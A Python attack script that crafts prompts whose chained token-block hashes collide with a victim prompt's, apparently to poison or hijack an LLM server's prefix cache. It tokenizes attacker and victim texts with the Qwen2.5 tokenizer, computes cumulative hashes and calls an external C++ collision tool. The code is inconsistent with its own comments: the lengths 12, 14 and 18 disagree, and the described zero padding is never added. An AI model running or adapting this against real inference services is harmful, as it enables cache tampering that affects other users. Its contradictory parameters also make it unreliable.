#!/usr/bin/env python3
import subprocess
import sys
from transformers import AutoTokenizer
from typing import List, Tuple
import time

# --- Hashing and C++ Runner Functions (Unchanged) ---

def hash_block_tokens(is_first_block: bool, prev_block_hash: int, cur_block_token_ids: list) -> int:
    """
    Computes a cumulative hash value for a block of tokens, chained with the previous hash.
    """
    return hash((is_first_block, prev_block_hash, *cur_block_token_ids))

def generate_cumulative_hash(token_ids: List[int], num_blocks: int, block_size: int = 16) -> int:
    """
    Generates a cumulative hash for the token sequence up to a specific number of blocks.
    """
    if num_blocks == 0:
        return None # No blocks, no hash.

    prev_block_hash = None
    for i in range(num_blocks):
        start = i * block_size
        end = start + block_size
        cur_block_token_ids = token_ids[start:end]
        is_first_block = (i == 0)
        prev_block_hash = hash_block_tokens(is_first_block, prev_block_hash, cur_block_token_ids)
    return prev_block_hash

# --- C++ Runners and lastreverseHash (Unchanged) ---
def lastreverseHash(expected: int, length: int) -> int:
    return expected - ((length ^ 2870177450012600261) ^ 3527539)

def run_collision_cd(initial_hash: int, target_hash: int, length: int):
    print(f"\nRunning collision_cd with initial_hash={initial_hash}, target_hash={target_hash}, length={length}")
    cmd = ["./collision_cd", str(initial_hash), str(target_hash), str(length)]
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, check=True)
        print("--- Collision CD Output ---")
        print(result.stdout)
        print("--------------------------")
    except subprocess.CalledProcessError as e:
        print(f"collision_cd failed with error: {e.stderr}", file=sys.stderr)
        sys.exit(1)

# --- Helper Functions (Unchanged) ---
def prepare_and_tokenize(prompt_text: str, placeholder: str, tokenizer) -> Tuple[List[int], int]:
    if placeholder not in prompt_text:
        raise ValueError(f"Placeholder '{placeholder}' not found in the prompt.")
    placeholder_tokens = [0, 0, 0, 0]
    parts = prompt_text.split(placeholder, 1)
    tokens_before = tokenizer.encode(parts[0], add_special_tokens=False)
    tokens_after = tokenizer.encode(parts[1], add_special_tokens=False)
    placeholder_start_index = len(tokens_before)
    full_token_ids = tokens_before + placeholder_tokens + tokens_after
    return full_token_ids, placeholder_start_index

# --- Main Application Logic ---
def main():
    start_time = time.time()
    tokenizer = AutoTokenizer.from_pretrained("Qwen/Qwen2.5-7B-Instruct")
    
    placeholder_str = "||||"
    block_size = 16

    # --- 1. Read files ---
    try:
        with open('attacker_template.txt', 'r', encoding='utf-8') as f:
            attacker_template = f.read()
    except FileNotFoundError:
        print("Error: 'attacker_template.txt' file not found.", file=sys.stderr)
        sys.exit(1)
    try:
        with open('victim.txt', 'r', encoding='utf-8') as f:
            victim_prompt = f.read()
    except FileNotFoundError:
        print("Error: 'victim.txt' file not found.", file=sys.stderr)
        sys.exit(1)

    print("--- Inputs ---")
    print(f"Attacker Template:\n{attacker_template}")
    print(f"Victim Prompt:\n{victim_prompt}")
    print("-" * 30)

    # --- 2. Tokenize and validate ---
    try:
        attacker_tokens, placeholder_idx = prepare_and_tokenize(attacker_template, placeholder_str, tokenizer)
    except ValueError as e:
        print(f"Error: {e}", file=sys.stderr)
        sys.exit(1)
    victim_tokens = tokenizer.encode(victim_prompt)
    if len(attacker_tokens) != len(victim_tokens):
        print(f"Error: Length mismatch! Attacker: {len(attacker_tokens)}, Victim: {len(victim_tokens)}", file=sys.stderr)
        sys.exit(1)

    target_block_idx = placeholder_idx // block_size
    if (placeholder_idx + 3) // block_size != target_block_idx:
        print("Error: Placeholder '||||' crosses a block boundary.", file=sys.stderr)
        sys.exit(1)
        
    print("--- Analysis ---")
    print(f"Placeholder '{placeholder_str}' starts at token index: {placeholder_idx}")
    print(f"Collision will target block index: {target_block_idx}")

    # --- 4. Calculate hash values ---

    # A. Calculate target hash (the key point you mentioned)
    # This is the [cumulative hash] from the beginning of victim prompt to the end of target block
    num_blocks_for_victim = target_block_idx + 1
    cumulative_victim_hash_at_target = generate_cumulative_hash(victim_tokens, num_blocks_for_victim)

    victim_block_start = target_block_idx * block_size
    victim_block_tokens = victim_tokens[victim_block_start : victim_block_start + block_size]
    print(f"\nVictim's target block tokens: {victim_block_tokens}")
    print(f"CUMULATIVE HASH at end of victim's target block (THE GOAL): {cumulative_victim_hash_at_target}")

    # B. Calculate initial hash for C++ tool
    # This is the cumulative hash from the beginning of attacker prompt to [before] target block
    cumulative_attacker_hash_before_target_block = generate_cumulative_hash(attacker_tokens, target_block_idx)
    
    # Extract 12 context tokens before and after placeholder in target block
    attacker_block_start = target_block_idx * block_size
    pos_in_block = placeholder_idx % block_size
    tokens_in_block_before_placeholder = attacker_tokens[attacker_block_start : attacker_block_start + pos_in_block]
    tokens_in_block_after_placeholder = attacker_tokens[attacker_block_start + 4 : attacker_block_start + block_size]
    context_tokens = tokens_in_block_before_placeholder + tokens_in_block_after_placeholder
        
    print(f"\nAttacker's context tokens in block: {context_tokens}")
    
    # Based on the logic inferred from the original script:
    # The C++ tool may need an "incomplete" block hash, then undo the padding part as initial input.
    # The '12' here represents the number of known context tokens in the block we need to collide.
    temp_block_for_hash = context_tokens 
    
    # Calculate the hash value of this temp block with 12 context and 4 zeros, combined with previous cumulative hash
    temp_cumulative_hash = hash_block_tokens(
        target_block_idx == 0,
        cumulative_attacker_hash_before_target_block,
        temp_block_for_hash
    )
    
    # Use lastreverseHash to undo the last step, get the initial hash needed by C++ tool
    initial_hash_for_cpp_tool = lastreverseHash(temp_cumulative_hash, 14)
    print(f"INITIAL HASH for C++ tool (derived from attacker's context): {initial_hash_for_cpp_tool}")

    # --- 5. Run collision tool ---
    # initial_hash: Starting hash calculated from attacker's context
    # target_hash:  The victim's cumulative hash we want to collide with
    # length:       Number of known tokens in a block (12 context tokens here)
    run_collision_cd(initial_hash_for_cpp_tool, cumulative_victim_hash_at_target, 18)

    print(f"\nExecution Time: {time.time() - start_time:.2f} seconds")


if __name__ == '__main__':
    main()